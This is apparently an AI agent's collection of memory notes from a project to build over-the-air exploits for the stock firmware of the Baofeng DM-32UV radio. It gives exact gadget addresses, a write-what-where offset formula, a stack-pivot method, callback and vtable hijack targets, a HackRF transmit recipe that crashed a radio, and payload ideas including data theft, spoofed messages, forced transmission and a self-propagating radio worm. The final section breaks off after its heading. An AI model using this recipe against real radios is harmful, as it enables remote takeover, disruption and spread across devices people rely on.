  modified: 2026-12-01T00:56:17.543Z
---

The exploit-primitive taxonomy in EXPLOIT_PRIMITIVES.md (write-what-where, full register/PC control, FSOP/callback, ROP, stack pivot) was **proven on the Open25 FreeRTOS build**. The STOCK DM-32 and the instrumented testbed both run **µC/OS-III (Micrium)**. 2026-11-30 re-model → `EXPLOIT_PRIMITIVES_UCOS.md` ([[dm32-exploit-primitives]] is the FreeRTOS original).

**UPDATE 2026-12-03 — the §1.6 TCB-StkPtr pivot and the context frame are now FIRED & 1:1-VALIDATED ON REAL HARDWARE** (live Radio A, build c5e2572a, via the dbg2 debuglink; full writeup `memory_corruption_primitives.md` + `rtos_flow_redirection_targets.md`). Three refinements to the model below:
- **StkPtr → fake frame = PROVEN (P6), not a pending crash-oracle test.** Repointing a TCB's StkPtr at a POKEd fake frame yields **10/10 attacker-controlled GPRs + PC**, identical QEMU and hardware. Caveat learned: **r4(+0x10) and r6(+0x18) must stay cloned** from a real frame (the restore trampoline dereferences them); sentinels there fault.
- **The restore is TWO-STAGE, so PC-control is at BOTH +0x40 and +0x48 (not just +0x40).** On the live build the single-word PC slots are StkPtr+0x40 (stage-1) and StkPtr+0x48 (stage-2 `rte` EPC; app tasks resume at 0x03067ea6). **+0x34 is r13, NOT the PC** — writing the gadget there only corrupts a register (the original wedge). +0x48 is the clean reversible slot. (Verified by even-unmapped-sentinel → fault-EPC on QEMU and HW.)
- **Live scheduler globals: OSTCBCurPtr=0x42238, OSTCBHighRdyPtr=0x429e4.** HighRdy is self-healing (OSSched recomputes it each schedule). **The one QEMU↔HW discrepancy (A/B-pinned, P9b vs P9c): corrupting OSTCBCurPtr is conditionally fatal** — a fake TCB with a VALID (cloned) StkPtr is 1:1 clean on QEMU and hardware (CurPtr reverts to idle); a fake TCB with an INVALID (sentinel) StkPtr faults on hardware only (vec6/trace @OSTimeGet, prio-0 ISR Queue Task), because HW derefs `*CurPtr->StkPtr` in the halt window and QEMU doesn't. Rule: build fake TCBs with a VALID StkPtr. Vector redirect via VBR[16]=0x10040 also proven (advance EPC before `rte`). **Live OS_TCB layout (HW-confirmed): StkPtr@+0, StkLimit@+0x08, NamePtr@+0x20, StkBase@+0x24, Entry@+0x28, Prio@+0x37, StkSize@+0x38.** (Addresses here are the live c5e2572a build; the 0x3a298 testbed addresses below are from the earlier playground build.)

**UPDATE 2026-12-03 — §1.2 write-what-where WRITER TASK IDENTIFIED (live Radio A, build c5e2572a, via the dbg2 freeze-watch).** The bug#2 reassembler (fn `0x03024fd8`, struct@`0x3bfd4`, buffer@`0x3c02e`, counter@`0x3c358`) runs in the **"sysint" task (prio 17, TCB `0x00033f70` on a fresh boot), NOT an ISR** (int nesting 0) — so the arbitrary write executes in sysint's task context. Caught by arming `dbg2 watch set <tgt> 8 --mode freeze --crit`, firing the OTA `screen` write, and reading `fault cur`: the frozen context was TCB `0x33f70` "sysint" prio 17 with XIP `.text` return addresses `0x0300c518`/`0x0300c85a` (the reassembler call chain) on its stack. The WWW itself was re-walked byte-exact across four dead-BSS targets (0x43100–0x43400, each V = addr−0x3bfd4−0x5A−10; +0x100 addr = +0x100 V, no collateral). Note the dbg2 watch is a *software* watchpoint sampled at tick/crit boundaries (not a HW data breakpoint), so it pins the writer *task* and proves the bytes landed + froze on the change, not the exact store PC; `--tick` sampling catches the Idle task instead (prio 63 — the memcpy finishes before the next tick samples). Full table + capture: FrameReassembler `memory_notes/dm32-live-injection-findings.md` (2026-12-03) and `writeups/DM32_BUG2_RF_WRITE_RECIPE.md`.

**UPDATE 2026-12-05 — §1.2 reassembler path is CRYPTO-FREE (static RE).** The confirmed-data reassembler `0x03024fd8` (and its copy helper `0x2b338`) contain no call to the DMR cipher engine `0x15bd4` and no reference to the RX crypto context `0x3f474`; privacy is a voice-superframe XOR (`0x157f4`, 49 bits/frame) wired to the vocoder, and the lone data-region crypto call (`0x3027824→0x15bd4`) is a **different** jump-table arm (`0x30276f4`, a PI-header+TX-context transmit service), not the reassembler. **Consequence: a receiver with the encrypted flag ON still takes the OTA write-what-where with full byte control** (no keystream scramble on the bytes the reassembler copies). Full evidence: [[dm32-reassembler-crypto-independence]].

Key results:
- **µC/OS context frame (lynchpin), VERIFIED LIVE on hardware**: 0x44 (68 B) frame, r0-r13 @0x00-0x37, r15 @0x38, PSR(EPSR/cr2) @0x3C, PC(EPC/cr4) @0x40 — reversed 1:1 from the stock restore epilogue @0x03002290 (my testbed `ucos3_playground/src/port/os_cpu_a.S`: OSCtxSw @ reversed stock 0x300225c). Confirmed by peeking a blocked cds task's saved frame (TCB @0x3a298, StkPtr @TCB+0 → frame; r15/PC @0x38/0x40 were a .text addr, PSR @0x3C=0x80000141, r11=0x3a270=the event flag it pends on). Same C-SKY geometry as the FreeRTOS frame — only the restore CODE PATH differs.
- **RTOS-INDEPENDENT, unchanged**: §1.1 stack overflow (compiler epilogue + firmware bug#1 addAprsRecord buf+116), §1.2 write-what-where (firmware bug#2 reassembler struct@0x3bfd4), §1.4 no-NX inject, all platform facts (no canary/NX/ASLR, MPU-not-MMU).
- **§1.6 stack pivot RE-MODELED (FreeRTOS gadget gone)**: FreeRTOS `port_restore` (PIVOT 0x10e38 / 0x10de8) does NOT exist in µC/OS. Native µC/OS pivot: a write-what-where (bug#2) overwrites a target TCB's **StkPtr (TCB+0)** with a ptr to a POKEd fake 0x44 frame → the next OSCtxSw/OSIntCtxSw does `ld.w r14,(TCB,0)` then the shared restore → `rte` → FULL r0-r13 + r15 + PC + PSR control (stronger than the epilogue's r4-r11). TCB StkPtr addrs are fixed (cds TCB 0x3a298+0). NOT yet fired on HW (would crash → crash-oracle; testable via dbglink: poke fake frame + poke a TCB StkPtr + wake that task).
- **§1.5 ROP gadgets RE-FOUND in the stock µC/OS image (2026-11-30)**: scanned `emu/fw/GD25080ETIG.BIN` .text (XIP base 0x03000000, flash offset=XIP−0x03000000; layout confirmed via addAprsRecord @0x03061FDC) with `parser_audit/tools/gadget_scan.py` (parses a csky-elf-objdump .dis). Arg-marshal `rN<-ctrl;…;pop{..,r15}`: r0=134, r1=50, r2=64, r3=31 → full r0-r3 arg control. Verified marshal: **0x03002132** = `mov r0,r4; pop {r4,r15}`. Call-gadgets (clean-return) `jsr r3;…;pop{..,r15}`: 9, e.g. **0x0302ae88** = `jsr r3; pop {r4-r7,r15}`. Restore/pivot @0x03002290. Full list: `parser_audit/STOCK_UCOS_GADGETS.txt`. (Open25 FreeRTOS addrs 0x0300DE00 etc. do NOT transfer.) Chains not yet fired on HW.
- **§1.3 callback — RE'd in the stock µC/OS binary (2026-11-30), defcb CONFIRMED 1:1**: 58 indirect-call-via-RAM-pointer sites, 20 singletons (full list `parser_audit/STOCK_UCOS_CALLBACKS.txt`). The testbed's defcb is REAL: two slots at **0x3e16c** + **0x3e174** (RAM), each `{fn@+0x0, arg@+0x4}`; drain at **0x03032aa0** does `fn=*slot; arg=*(slot+4); jsr fn; *slot=0` (call-then-clear; jsr@0x03032ab6/0x03032ac8) — == testbed g_defcb.slot[2]/Defcb_Drain. WWW target: write fn→0x3e174, arg→0x3e178 → drain calls it. FSOP vtables in modem AHB SRAM: **0x18000834** (8 method fn-ptrs), **0x18000ab8** (7), **0x18000a84** (1 @+0x4, in the 0x3029-0x302b data path). OS_TMR.CallbackPtr @OS_TMR+0x8 = separate potential target, but testbed has OS_CFG_TMR_EN=0; confirm stock uses OS_TMR (OSTmr_Task). STILL TBD: the defcb drain's CALLER (task vs inline handler — slots written via computed addr, no literal xref); stock OS_TMR usage.

User's directive: get this fidelity "super high" BEFORE OTA exploitation. Order: finish re-model verification (fire the µC/OS pivot; re-find stock gadgets; RE the callback site) → THEN OTA. See [[dm32-fd6818-rf-rx]] (OTA RX + bug#2 OTA DoS already demonstrated).


---

<a id="doc-firmware-memory-notes-dm32-exploit-primitives-md"></a>
## Firmware/memory_notes/dm32-exploit-primitives.md

---
name: dm32-exploit-primitives
description: DM-32UV (CK803S) exploit-primitive taxonomy + tool-verified platform facts; companion doc location
metadata:
  node_type: memory
  type: reference
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-28T23:38:31.021Z
---

Exploit-primitive nomenclature mapped onto the DM-32UV main CPU (CK803S/CSKYv2), the complement to the payload oracle. Full writeup: `~/Documents/dm32_mi_research/EXPLOIT_PRIMITIVES.md` (companion to `RCE_WRITEUP.md`).

**Tool-verified platform facts (the "no mitigations" model):**
- No stack canary (no `__stack_chk_*` symbols, no `-fstack-protector` in CMake).
- No NX / W^X: `.ramfunc` linked **RWE**; shellcode at `pg_table` 0x23450 (.bss RAM) executes. MPU is coarse region-based, no MMU.
- No ASLR: all VMAs static.
- Fault only on **unmapped** access or bad **fetch** (vector 2, `v=00000002`); in-range writes land silently → invisible corruption unless it hits used control data.
- Memory map (from rfoundry_dm32.elf): bootloader 0x03000000–0x0300BFFF (R-E, never flashed = recovery); `.text` 0x0300C000; RAM `.data` 0x13D48 / `.bss` 0x13F28–0x30B0C / `.stack` 0x30B0C; task stacks live in .bss (overflow faults seen ~sp 0x2CF90).
- CSKYv2 ABI: r0-r3 args/r0 ret; r4-r11 callee-saved (restored by `pop {..,r15}` which returns); r14=SP, r15=LR; `rts`==`jmp r15`.

**Primitive ↔ construct map (all HW-proven except where noted):**
- Stack overflow → full register + PC control: constructs 1 (buf+36) & 5 (bug#1 APRS, buf+116). Construct 5 trace: r4..r11=41414141, pc/lr=deadbee*.
- Write-what-where/write-N: construct 2 (direct write4) & 4 (bug#2 reassembly, offset counter @struct+0x384, V=T-base-0x5A-10; verified PEEK 0x4E000=0xC0FFEE42).
- Indirect-call/vtable hijack (FSOP analog): construct 3 (pc=42424242, lr=call site). Real target: `dmrDataEnv_t` fn pointers (env.packet/position) called on RX.
- Code injection (no-NX): all 6 payloads run from 0x23450, benign ones clean-return to 0x03036D4C.
- **ROP single-gadget chain: HW-FIRED 2026-11-28.** construct-5 overflow set r4=0xCAFEBABE + saved-r15=real gadget `0x0300DE00` (`radio_p25_tx_prepare+0xc`: `mov r0,r4 ; pop {r4,r15}`); fault trace `r0=cafebabe r4=44444444 pc=deadbee e` = gadget marshalled r0<-r4 AND chained to the sentinel via its own pop, no injected code. Driver: `playground/host/itl.py ropchain`. Also 2-HOP (`itl.py ropchain2`): routes through gadget A twice (A→A→sentinel), trace `r0=bbbb0002 r4=cccc0003 pc=deadbee e`, sp advanced one extra pop — proves the ROP stack drives SUCCESSIVE gadget invocations. Open25 .text gadget (stock gadgets differ; stock 2-gadget codec-reg chains are QEMU-only, see `parser_audit/STOCK_RCE_ROP.md`). Gadget inventory: 221 chainable `mov r0,r4;pop` in Open25 (`parser_audit/tools/gadget_scan.py` on the objdump). Construct-5 slot map (bug#1): r4@payload[84:88], r5-r11@[88:116], saved-r15@[116:120], ROP stack from [120:]. Construct-1: r4@[32:36], r15@[36:40].
- **ROP DISTINCT-GADGET chain: HW-FIRED 2026-11-28** (`itl.py ropdistinct`). Two DIFFERENT gadgets B=`0x300edf0`(`movi r3,1; mov r0,r3; pop{r4,r15}`) then A=`0x0300DE00`, off one overflow: trace `r3=1`(only B writes r3) + `r0=a11aa11a`(A's mov r0,r4) + `pc=deadbeee` = both ran in sequence B→A→sentinel. Closes "only reused one gadget".
- **ROP multi-gadget CLEAN-RETURN (calls a live routine, radio SURVIVES): HW-FIRED 2026-11-28** (`itl.py cleanret`). construct-5 → saved-r15=jsr-gadget `0x304a058`(`hrc7000_audio_bits+0x28`: `jsr r7; pop{r4-r7,r15}`), r7=`pg_benign_cb`(0x3037cec, a real routine: counter[0x24744]++; rts). `jsr` sets a REAL return so the leaf routine does NOT loop on r15 (the csky rts-trap); its rts re-enters the gadget's pop, which resumes at the debuglink poll-loop epilogue `0x3036ff6` → clean unwind to hostlink_task. PROOF = counter 0→1 (routine called) + uptime grew, same serial link, NO fault (radio lived). KEY: pg_aprs_store saves+restores r4-r11, so the overflow MUST restore callee-saved r6-r11 to their live originals (leaked via `itl.py fault3`: r6=1,r7=0x2e81c,r8=0x23f60,r9=0x30647ac,r10=0x23f64,r11=0) or hostlink_task resumes with garbage r8 and faults; r4/r5 exempt (poll epilogue reloads them). Constants in `CR_ORIG` in itl.py.
- STILL not HW-fired: r14 **stack pivot** (relocate the ROP stack via attacker-controlled r14), bug-derived arbitrary read. Honest gap. ALSO still debuglink-delivered, not RF (see [[dm32-ota-rx-test]]); RF delivery + looping-TX pivot is the active next step.

Stock addrs: reassembly 0x03024FD8, addAprsRecord 0x03061FDC.

Payload brainstorm (see doc §4): low-risk/RAM-only recommended = codeplug exfil, spoofed-message injection, monitor-open, channel hop. High-impact = DMR self-propagating worm (describe first). **Codepage/flash-persistence = explicitly NOT built** (user instruction); only persistent+brick-capable technique; bootloader region must never be touched.

Related: [[dm32-instrumented-testbed]] [[dm32-stock-aprs-overflow]] [[dm32-stock-lc-oob]] [[harvard-overflow-impact]] [[dm32-aprs-packet-format]]


---

<a id="doc-firmware-memory-notes-dm32-fd6818-rf-rx-md"></a>
## Firmware/memory_notes/dm32-fd6818-rf-rx.md

---
name: dm32-fd6818-rf-rx
description: "DM-32 RF front-end is an FD6818; how to tune it + read RSSI (real RX stage 1, working on HW)"
metadata:
  node_type: memory
  type: reference
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-30T23:03:17.659Z
---

The Baofeng DM-32UV RF transceiver is a **FD6818** single-chip VHF/UHF (synth internal, no divider math — RX freq written directly in 10 Hz units). The HR-C7000 is baseband only; the FD6818 has its own reference and does NOT need the HR-C7000 powered to tune/lock/read RSSI (HR-C7000 is only for DMR decode + audio).

**Bus:** bit-banged 3-wire off SoC GPIO — CS=pin 0x18 (low=sel), CLK=0x07, DATA=0x08 (bidir). Frame: CS low; write = 24 bits `(reg&0x7F)<<16 | val` MSB-first (bit7 of addr=read flag); read = 8 addr bits `|0x80`, release DATA, 16 bits in sampled on CLK rising; ~1µs half-bit. GPIO: bank A 0x14020000 / B 0x14100000 / C 0x14110000, DR@+0, DDR@+4 (1=out), EXT@+0x50 (read). LNA: VHF pin 0x22, UHF pin 0x24 (UHF band ≥280 MHz).

**Tune(hz):** `f=(hz+5)/10`; `0x30←0` (idle); band words `0x1A`/`0x40` from the band table (VHF 136-174 → r1A=0xAF28,r40=0x375C); `0x38←f&0xFFFF`; `0x39←f>>16`; bandwidth `0x43` (FM12.5=0x4008, DMR=0x4048); `0x30←0xBFF1` (RX). States: IDLE=0, RX=0xBFF1, TX=0xC1FE (never RX↔TX direct). Init first: `0x00←0x8000`, 10ms, then init_table + post_init_table + fm_table (all transcribed verbatim in bsp/rf.c).

**RSSI/lock:** read `0x67` → raw=(v&0x1FF)>>1, dBm=raw−160. Noise/squelch: read `0x65` → noise=(v&0xFF)+25 (empty-channel raw ~43-64, carrier ~8, lower=signal). Lock: read `0x0C` bit9 (mask 0x0200); real lock = 3 set reads in a row 1ms apart.

Working on HW 2026-11-30 in the µC/OS testbed (`ucos3_playground/bsp/rf.c`): tuned 146.520 MHz, synth LOCKED, RSSI a live fluctuating floor ~−132 dBm. Peekable globals g_rf_lock@0x1408c, g_rf_r67@0x14080, g_rf_rssi_dbm@0x14084, g_rf_noise@0x14090, g_rf_freq_cur@0x14088; poke g_rf_freq_req@0x10000 (Hz) to retune (Rf_Poll picks it up). LCD shows freq/lock/RSSI/noise. (Two RF sections exist; the newer needs FD6818 "set-up B" — not yet ported, default set-up locked on this unit.)

Stage 2 (HR-C7000 DMR RX) — IN PROGRESS, blocked. `bsp/hrc_rx.c` ports it 1:1 from Open25: analog front-end (hrc_modem_analog_init: ADC_CTRL 0x140D0000 reset, DAC 0x140F0000), codec clock chain (byte regs at BUF 0x9C0+reg; CR_CK=0x40), power_on_init DMR constants + ETSI sync words (0x13C-0x160, set bit31 on H to enable) + thresholds/RS masks, dmr_enter (WORK_MODE 0x80→0x6E), chip_rx_restart (DMO/passive L2_CONTROL=0xC0, any-CC LOCAL_CC=0x100 + RF_MODE bit12 clear=0x03268860, TXRX 0xC00000→0x40, SLOTON 0x05). Polled RX (no IRQ): Hrc_RxPoll drains SYS_INTERP_LIST(0x398) bit3 SYS_DEFRAME, reads RX_TYPE_INFO(0x390), copies 12/18/24 B from RX RAM 0x160004B0. Driven from a UART-idle hook in BSP_UART_Getc (g_uart_idle_hook). FD6818 DMR mode = Rf_SetModeDmr (dmr_table).

BLOCKER (2026-11-30): the DMR signal IS received (FD6818 RSSI -90 dBm during a HackRF `dmr_dmo_140.cu8` transmit @146.550, -s 2000000 -x 40 -a 0), but the HR-C7000 demod raises ZERO interrupts: SYS_INTERP_LIST(0x398), LAYER2_STATUS(0x41C), RECV_INFO_COUNT(0x164), RX_INFO(0x394) all static 0, no deframe (SYS bit3), despite WORK_MODE=0x6E and the poll hook running (g_rx_poll_calls climbs ~130M/read).

RULED OUT (do not re-chase): (1) CLOCK — gates already on (0x1100002C reads 0x00FF07FF before+after a 0xFFFFFFFF write; upper gate bits + 0x11000028 modem bits are NOT writable on the loader clock; 0x11000004/0x10 PLL re-init HANGS on the lock-wait). The modem IS clocked (register access works) and in DMO/passive the slot counter is signal-driven (static 0 = not-yet-synced, expected — per dm32_sysreg.c:336-359). (2) FREQUENCY — no deframe across a -5..+5 kHz HackRF sweep. (3) audio route — added PIN_SPK_SOURCE/PTB15=0 + PIN_MIC_PATH/PTB14=1 (GPIOB 0x14100000 bits 15/14; per Open25 speaker_source: PTB15=1 takes the FD6818 off the ADC) — no change. All documented RX init confirmed in place (codec CR_CK=0x40, ADC_CONTROL|=0x41C3, DAC_CONTROL=0x8000001B, SYS_SOFT_RSTN 0x190, THRESHOLD 0x0978786F, RECV sync words + bit31 on MS/BS/TDMA1/2, hrc_modem_analog_init).

RESOLVED (2026-11-30 later): RX WORKS. The blocker was never the clock — it was (1) the WRONG TEST SIGNAL and (2) a missing per-slot re-arm.
- PROVEN OTA RECIPE = `hackrf/dmr_tx/tx_crash.py` (NOT dmr_dmo_140.cu8 / fire_corrected which use the old closed-eye modulator): devs_to_iq_c4fm RRC a=0.2 integer sps, **fs=2_001_600**, **+1750 Hz** offset, **288-sym preamble + 156-sym TDMA gaps**, confirmed-retry, 145.525 MHz. `tx_crash.py benign --radio hackrf --confirm` → RadioFoundry rx_bursts 0→6. The HackRF must be CABLED TO THE BAOFENG (earlier shots went into the bladeRF — wrong device).
- PER-SLOT RE-ARM FIX (the RX blocker, audit gap C1, NOT the clock): reference rx_tick re-writes LAYER2_TXRX_CTRL=TXRX_RX(0x40) every timeslot tick (SYS_INTERP_LIST bits 0/1); testbed wrote it once → received only the first slot's burst. Added to Hrc_RxPoll → deframe of a confirmed frame went ~1 → 38 data bursts. No risky PLL reprogram needed.
- Testbed now RECEIVES real OTA DMR and FEEDS it to the cds exploit parser (g_rx_fed; RxShim_Inject from Hrc_RxPoll). Real pipeline: HackRF → FD6818 → HR-C7000 deframe → cds → bug parsers.

bug#2 OOB **FIRED OTA on the modded image (2026-11-30)** — DoS variant, with the counter-march OBSERVED (the oracle the stock radio lacked). With the per-slot re-arm + feed + constant-seq (g_reasm_force_seq=0): real tx_crash `dos` frames (HackRF cabled) drove the reassembler counter 0→516 (43 blocks×12, read via peek 0x3c358), a following frame crossed offset 810 (the counter field) → self-hijack → arbitrary write → HARD-LOCK (dbglink dead, no WDT recovery; battery pull to recover → reboots the testbed). Matches bug2-stock-ota-RESULT.md. Caveats: reached by accumulation ACROSS frames (per-frame deframe ~46% on testbed vs 76% RadioFoundry vs ~100% stock), so block 81 didn't land in one packet → the write TARGET was UNCONTROLLED (DoS, not yet controlled write-what-where). Full writeup: bug2-ota-ucos-RESULT.md. For a CONTROLLED OTA write-what-where: raise single-packet deframe (the deferred clock fix / tighter coupling) so block 81's chosen V lands, model confirmed 10-byte stride + DBSN, get the data header to deframe. bug#1 OTA (oversized APRS record) not yet tried on the testbed (radio was hung).

(earlier status, now superseded:) bug#2 OOB did NOT yet FIRE OTA (well-characterized, deep DMR-protocol + RF-limited):
(a) Reasm_Dispatch keys new-seq off seq (cds uses seq=data[0], varies per real block) → resets instead of accumulating; needs a CONSTANT per-packet seq (the shim fed constant data[0]=0x10). (b) CONFIRMED rate-1/2 = 10-byte data/block (DBSN+CRC-9 overhead) so block 81 × 10 = offset 810 hits the counter; testbed feeds 12 B (unconfirmed stride). Need header→confirmed-mode→stride-10→DBSN-order. (c) BLOCK LOSS is the hard limit: RadioFoundry 62/82 (76%), testbed 38/82 (46%); even 62×10=620 < 810, so neither reaches block 81 in ONE packet at this RF. Stock radio DID fire it (tighter coupling / ~100% deframe). The deframe-rate gap (62 vs 38) IS clock-related (testbed on the slow loader clock) — the clock fix (safe park-on-oscillator reclock, deferred: brick risk unattended) is the lever to raise the testbed's rate toward RadioFoundry's.

AUTONOMOUS REFLASH both ways (no user/PTT+SK1): `flash_self.py IMG --dev 83120` (via testbed dbglink) and `stubtool.py 83120 --rfoundry-enter --board dm32 --write-app IMG --boot reset` (via a running RadioFoundry). Reference receiver+oracle = RadioFoundry classic-rxmon (open25/.../build/classic-rxmon/rfoundry_dm32.bin); drive with rfoundry_debug.py (peek, view --section dmr_data_stats, radio mode dmr/freq). Full write-up: ucos3_playground/FIDELITY_AUDIT.md. See [[dm32-ota-rx-test]], [[dm32-hw-lcd-atwill-reflash]].


---

<a id="doc-firmware-memory-notes-dm32-gadget-scan-md"></a>
## Firmware/memory_notes/dm32-gadget-scan.md

---
name: dm32-gadget-scan
description: DM-32 stock .032 *OP gadget census + the RX→TX and LED-morse control chains
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-12-01T06:45:52.714Z
---

*OP gadget scan of the genuine stock **.032** app text (`scratchpad/stock_text.dis`, 189,555 insns) for the
DM-32UV CF-hijack work. Deliverable: `~/Documents/dm32_mi_research/DM32_032_GADGET_SCAN.md`.

**Census (measured):** ROP 439 `rts` + arg-marshal r0/r1/r2/r3 = 134/50/64/31 (full r0–r3 arg control) ·
JOP 86 `jmp rN` · COP 102 `jsr rN` · SROP = µC/OS `rte` 0x44 ctx frame (full reg+PC+PSR) · FSOP = OS_TMR
CallbackPtr (self-triggering) + SRAM tables · DOP = direct MMIO. **Delivery rank: FSOP > SROP > ROP/COP**
(this radio's write primitive is a single-word WWW: bug#2 reassembler or debuglink poke → FSOP is the fit).

**RX→TX pivot:** call stock `rf_tx_enable_sequence` (whole TX-key in one void fn: antenna→settle→FD6818
retune→PA/band→TX DAC ramp→PTT bit). Deliver by writing its addr into a self-triggering TMR CallbackPtr
(TMR#1 0x3e140+8 period 10, TMR#2 0x3ebb0+8 period 6). **OPEN ITEM:** its .032 address — dm32uv-re symbol
(0x0002b440) is .048/version-shifted. Re-map before firing: signature-scan .032 IRAM for busy_wait immediate
trio 0x4b0/0x3e8/0x320 in one fn, or PTT-trace live. See [[dm32-stock-aprs-overflow]] [[dm32-stock-lc-oob]].

**LED morse (dit=red / dah=green):** pure DOP, version-independent (hardware pins). Bicolour status LED =
GPIOB @ **0x14100000**: RED=bit0 (`<&portb 0 0>`=0x20), GREEN=bit1 (`<&portb 1 0>`=0x21), active-high.
`*0x14100000 |= 1` red on, `|= 2` green on. Stock SETs are gated on settings `block04[0x32]&4` clear
(tx_led_or_tone_off_conditional 0x03060a14) but a direct register write bypasses that. **Demo A** = blink
morse from host over the debuglink poke (safe, reversible, no TX, no injection — good first live demo).
**Demo B** = ~40B on-radio stub + TMR CallbackPtr (autonomous). Targets in [[dm32-stock-debuglink-patch]].


---

<a id="doc-firmware-memory-notes-dm32-hw-lcd-atwill-reflash-md"></a>
## Firmware/memory_notes/dm32-hw-lcd-atwill-reflash.md

---
name: dm32-hw-lcd-atwill-reflash
description: µC/OS port on the real DM-32 now has a working LCD + at-will serial reflash (no PTT+SK1)
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-30T20:02:03.336Z
---

On the real Baofeng DM-32 (RadioFoundry/Open25 layout), the µC/OS testbed port now has:

**Working LCD** (`ucos3_playground/bsp/lcd.c`): 240x320 ST7789 on the i8080 LCDC @0x12000000, backlight GPIO 0x0F, bus handoff `IO_DIPLEX2 (0x1100003C) &= 0xFFF80107`. Ported from Open25 `display_dm32.c`+st7789. Confirmed on-panel 2026-11-30 (user photo: "UC/OS DM-32" header + green text on teal 0x0208 fill). Includes an 8x8 font (0x20-0x5F) + `Lcd_Text`/`Lcd_Status`, and a lowest-prio `UiTask` (app.c) that redraws a radio-style screen 4x/sec from live counters `g_cds_rx_frames`/`g_cds_aprs`/`g_cds_dmr` (cds_task.c) + `TxShim_Get()`, with a blinking heartbeat. Text must fit 240px (scale 2 ≈ 15 chars; scale 3 clips).

**At-will serial reflash — WORKS, no PTT+SK1** (critical: user is blind, can't see the screen): `host/flash_self.py IMG --dev /dev/cu.usbserial-83120`. Needs the running port to answer dbglink `UCOS-DBG1` and to have `DBG_CMD_JUMP (0x50)`. It pokes Open25's universal stub to RAM 0x44000, JUMPs to it, then stubtool attaches (stub v7, ramps to 1.05 Mbaud) and writes only changed sectors (CRC-verified) + chip-resets. Verified 2026-11-30: 7 sectors, 1 s.

**Fallback reflash (proven, needs user to key update mode):** `open25/build/upstream/tools/dm32_migrate.py flash --image ucos_port_rfoundry.bin --codec-from <fw_archive/DM32.01.01.032.bin> --port /dev/cu.usbserial-83120 --yes` — writes via the Baofeng bootloader (PTT+SK1 at power-on); bootloader 0x03000000-0x0300BFFF never touched (recovery). Build: `make RFOUNDRY=1 HW=1 DBGLINK=1`; `cp app.bin ucos_port_rfoundry.bin`.

Open question the user raised: make the testbed "actually work like a DMR radio." The LCD screen is an honest DISPLAY over real counters, NOT an RF receiver. Real RX/TX = porting the synthesizer/PLL driver + HR-C7000 DMR modem config + AMBE codec (big, separate effort). See [[dm32-ota-rx-test]], [[dm32-instrumented-testbed]], [[dm32-screen-poc-qemu]].


---

<a id="doc-firmware-memory-notes-dm32-reassembler-crypto-independence-md"></a>
## Firmware/memory_notes/dm32-reassembler-crypto-independence.md

---
name: dm32-reassembler-crypto-independence
description: "DM-32 bug#2 confirmed-data reassembler path is crypto-free; DMR privacy is a voice-superframe layer only, so the encrypted flag does NOT affect the OTA write-what-where"
metadata:
  node_type: memory
  type: reference
  modified: 2026-12-05
---

**Question settled (2026-12-05, static RE of stock .032 `GD25Q80_xip_0x03000000.dis`):** does the DM-32UV run its DMR privacy keystream over the **confirmed-data packet** path that bug#2's reassembler consumes? **No.** The reassembler path is crypto-free; privacy is a voice-superframe construct. Therefore a receiver with the **encrypted flag ON still triggers the bug#2 write-what-where with full byte control** — the bytes the reassembler copies are never decrypted/transformed. ("Case 1" of the encrypted-slot analysis; no keystream-scramble DoS, no evidence of a clear-drop gate on this path.)

<a id="doc-firmware-memory-notes-dm32-reassembler-crypto-independence-md--why--three-disassembly-facts"></a>
#### Why — three disassembly facts
1. **The crypto engine is a voice/vocoder construct, RAM-resident.** Cipher dispatcher `0x00015bd4` (dispatches on `ctx[0]`), per-frame voice XOR `0x000157f4` (frame *f* XORs keystream bytes 7f…7f+6 onto its **49 vocoder bits**, then FEC), MI step `0x00014860`, PI-header builder `0x03023c40` ("copies the MI, never generates one"), TX/RX key contexts `0x3f0ac`/`0x3f474`. 18 masks × 49 bits per 360 ms superframe. It is DMRA voice privacy, not a block cipher over packet-data payloads. (See [[dm32-exploit-primitives-ucos]] platform map and the `mi_research/WRITEUP.md` firmware §B1/§B2 addresses.)

2. **The reassembler body `0x03024fd8` has NO crypto.** It touches only the RX struct/buffer region (`0x3bfd4`, `0x3c370`, `0x3bc04`, `0x3c37c`) and calls only `0x300d41c`, `0x2b338`, `0x300c154`. The append/copy helper `0x2b338` opens with `blsz r2,0x2b34c` — a length-gated byte-copy loop (the abused memcpy), not a cipher. **No `bsr 0x15bd4`, no `0x3f474` reference** anywhere in the reassembler or its copy helper. It consumes raw, already-deframed block bytes (strip DBSN+CRC-9 → append 10 at the running counter offset).

3. **The reassembler is one arm of a subtype jump table; crypto is a different arm, and it's TX.** The data dispatcher does `jmp r3` @`0x30286d4` (bounded `r0<11`) into 7 handlers: `30270dc, 302714c, 30276f4, 3027cd8, 3027dfc, 30249d4,` and **`3024fd8` (reassembler)**. The only crypto call in the whole region is `0x3027824 → bsr 0x15bd4` inside a **different** handler (`0x30276f4`), immediately after `bsr 0x3023c40` (PI-header build) and using the **TX** context `0x3f0ac` — i.e. an encrypted-*transmit* service, not an RX decrypt, not the reassembler. The `0x3f474` (RX-context) refs at `0x30284d8`/`0x302864e` are in sibling branches, each followed by `0x2b300/0x2b30c` + a byte store to `ctx+0xbf` = crypto-*state* bookkeeping (record announced alg/MI for the voice path), not a payload decrypt.

<a id="doc-firmware-memory-notes-dm32-reassembler-crypto-independence-md--corrects-a-corpus-hedge"></a>
#### Corrects a corpus hedge
The write-up's "encrypted data (SMS/GPS/LRRP) uses the same cipher as voice" was explicitly a **simulated** read of the HR-C7000 spec §17.3 (`mi_research/WRITEUP.md:94`), never confirmed wired in this firmware. The disassembly confirms it is **not** wired into the confirmed-data reassembly path on stock .032.

<a id="doc-firmware-memory-notes-dm32-reassembler-crypto-independence-md--scope--honesty"></a>
#### Scope / honesty
